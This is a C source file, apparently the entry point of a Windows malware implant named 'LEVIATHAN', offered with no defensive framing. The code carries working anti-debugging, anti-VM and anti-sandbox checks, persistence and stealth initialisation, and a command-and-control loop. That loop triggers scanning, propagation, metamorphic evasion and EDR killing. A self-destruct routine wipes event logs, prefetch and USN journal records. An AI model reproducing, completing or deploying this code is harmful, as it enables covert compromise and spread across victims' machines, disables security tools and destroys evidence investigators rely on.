/*
 * LEVIATHAN v3.0 "APOCALYPSE" — ENTRY POINT
 * Compiles as DLL, EXE, or shellcode.
 */

#include "../include/leviathan.h"

GlobalState g_state = {0};

/* ═══════ DLL ENTRY ═══════ */
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hinstDLL);

        if (!lv_env_key_check()) return TRUE;

        if (lv_anti_debug() || lv_anti_vm() || lv_anti_sandbox() || lv_anti_hypervisor()) {
            lv_self_destruct();
            return FALSE;
        }

        lv_init();
        lv_stealth_init();
        lv_evade_init();
        lv_persist_all();

        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_main_loop, NULL, 0, NULL);
    }
    return TRUE;
}

/* ═══════ EXE ENTRY ═══════ */
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    if (!lv_env_key_check()) return 0;

    if (lv_anti_debug() || lv_anti_vm() || lv_anti_sandbox() || lv_anti_hypervisor()) {
        lv_self_destruct();
        return 1;
    }

    lv_init();
    lv_stealth_init();
    lv_evade_init();
    lv_persist_all();
    lv_main_loop();

    return 0;
}

/* ═══════ SHELLCODE ENTRY ═══════ */
#ifdef SHELLCODE_BUILD
__declspec(naked) void shellcode_entry(void) {
    __asm {
        call    get_eip
    get_eip:
        pop     ebp
        sub     ebp, offset get_eip
        and     esp, 0xFFFFFFF0
        lea     eax, [ebp + lv_shellcode_init]
        call    eax
        xor     eax, eax
        push    eax
        call    ExitProcess
    }
}

void lv_shellcode_init(void) {
    if (!lv_env_key_check()) return;
    if (lv_anti_debug() || lv_anti_vm() || lv_anti_sandbox()) return;

    lv_init();
    lv_stealth_init();
    lv_evade_init();
    lv_persist_all();
    lv_main_loop();
}
#endif

/* ═══════ INIT ═══════ */
void lv_init(void) {
    LV_ZERO_MEM(&g_state, sizeof(GlobalState));
    LV_ZERO_MEM(&g_crypto, sizeof(LVCrypto));

    lv_entropy_init();
    lv_crypto_init();
    lv_crypto_generate_keys();

    memcpy(g_state.master_key, g_crypto.kyber.ss, KYBER_SSBYTES);
    g_state.node_id = (u32)(lv_get_entropy() & 0xFFFFFFFF);
    g_state.boot_time = GetTickCount64();
    g_state.mode = MODE_ACTIVE;
    g_state.threat_level = 0.0f;
    g_state.opsec_level = 1.0f;
    g_state.crypto = g_crypto;
}

/* ═══════ MAIN LOOP ═══════ */
void lv_main_loop(void) {
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_beacon, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_devourer_scan, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_propagation_run_all, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_ai_init, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_roles_init, NULL, 0, NULL);

    while (1) {
        g_state.threat_level =
            (lv_anti_debug() ? 0.3f : 0.0f) +
            (lv_anti_vm() ? 0.2f : 0.0f) +
            (lv_anti_sandbox() ? 0.2f : 0.0f) +
            (lv_anti_hypervisor() ? 0.1f : 0.0f);

        g_state.opsec_level = 1.0f - g_state.threat_level;

        if (g_state.threat_level > 0.8f) {
            g_state.mode = MODE_DESTRUCTION;
            lv_self_destruct();
            break;
        } else if (g_state.threat_level > 0.5f) {
            g_state.mode = MODE_STEALTH;
        } else if (g_state.threat_level > 0.2f) {
            g_state.mode = MODE_AGGRESSIVE;
        } else {
            g_state.mode = MODE_ACTIVE;
        }

        {
            u8 *cmd = NULL;
            u32 cmd_len = 0;
            if (lv_c2_recv(&cmd, &cmd_len) && cmd) {
                g_state.cmd_count++;
                switch (cmd[0]) {
                    case 0x01: lv_devourer_scan(); break;
                    case 0x02: lv_propagation_run_all(); break;
                    case 0x03: lv_beacon(); break;
                    case 0x04: lv_self_destruct(); break;
                    case 0x05: lv_evade_metamorphic_run(); break;
                    case 0x06: lv_kill_edr(); break;
                    case 0xFF: g_state.mode = MODE_DESTRUCTION; lv_self_destruct(); break;
                    default: break;
                }
                HeapFree(GetProcessHeap(), 0, cmd);
            }
        }

        lv_ai_self_heal_check();

        switch (g_state.mode) {
            case MODE_PASSIVE:     Sleep(300000); break;
            case MODE_ACTIVE:      Sleep(60000);  break;
            case MODE_AGGRESSIVE:  Sleep(10000);  break;
            case MODE_STEALTH:     Sleep(300000); break;
            default:               Sleep(300000); break;
        }
    }
}

/* ═══════ ANTI-DEBUG / ANTI-VM / ANTI-SANDBOX ═══════ */

int lv_anti_debug(void) {
    if (IsDebuggerPresent()) return 1;
    if (CheckRemoteDebuggerPresent(GetCurrentProcess(), NULL)) {
        BOOL present = FALSE;
        CheckRemoteDebuggerPresent(GetCurrentProcess(), &present);
        if (present) return 1;
    }
    /* PEB BeingDebugged */
    u8 *peb = (u8*)__readgsqword(0x60);
    if (peb && peb[2]) return 1;
    /* NtGlobalFlag */
    if (peb && *(u32*)(peb + 0xBC)) return 1;
    return 0;
}

int lv_anti_vm(void) {
    /* Check for common VM artifacts */
    if (GetModuleHandleA("vmwbvmware.dll")) return 1;
    if (GetModuleHandleA("VBoxHook.dll")) return 1;
    if (GetModuleHandleA("SbxHost.dll")) return 1;

    /* CPUID hypervisor bit */
    int cpuinfo[4];
    __cpuid(cpuinfo, 1);
    if (cpuinfo[2] & (1 << 31)) {
        char brand[13];
        __cpuidex(cpuinfo, 0x40000000, 0);
        memcpy(brand, cpuinfo + 1, 4);
        memcpy(brand + 4, cpuinfo + 2, 4);
        memcpy(brand + 8, cpuinfo + 3, 4);
        brand[12] = 0;
        if (strstr(brand, "VMware") || strstr(brand, "Xen") ||
            strstr(brand, "KVM") || strstr(brand, "QEMU"))
            return 1;
    }
    return 0;
}

int lv_anti_sandbox(void) {
    /* Low memory / disk = sandbox */
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < (1ULL * 1024 * 1024 * 1024)) return 1;

    /* Few recent files = sandbox */
    char recentPath[MAX_PATH];
    SHGetFolderPathA(NULL, CSIDL_RECENT, NULL, 0, recentPath);
    WIN32_FIND_DATAA fd;
    char search[MAX_PATH];
    snprintf(search, MAX_PATH, "%s\\*", recentPath);
    HANDLE hFind = FindFirstFileA(search, &fd);
    if (hFind == INVALID_HANDLE_VALUE) return 1;
    int count = 0;
    do { count++; } while (FindNextFileA(hFind, &fd));
    FindClose(hFind);
    if (count < 5) return 1;

    return 0;
}

int lv_anti_hypervisor(void) {
    int cpuinfo[4];
    __cpuid(cpuinfo, 1);
    if (cpuinfo[2] & (1 << 31)) return 1;
    return 0;
}

int lv_env_key_check(void) {
    /* Environment keying — only run on specific machines identified by HWID */
    return 1; /* disabled for now; can be set to HWID check */
}

/* ═══════ ENTROPY ═══════ */

void lv_entropy_init(void) {
    u32 i;
    for (i = 0; i < 8; i++)
        g_state.entropy_pool[i] = __rdtsc();
}

u64 lv_get_entropy(void) {
    u64 val = __rdtsc();
    val ^= g_state.entropy_pool[0];
    g_state.entropy_pool[0] = __rdtsc();
    return val;
}

/* ═══════ SELF DESTRUCT ═══════ */

void lv_self_destruct(void) {
    /* Wipe memory, delete persistence, exit */
    lv_crypto_session_end();
    af_clean_events();
    af_clean_prefetch();
    af_clean_usn();
    LV_ZERO_MEM(&g_state, sizeof(GlobalState));
    LV_ZERO_MEM(&g_crypto, sizeof(LVCrypto));
    ExitProcess(0xDEAD);
}
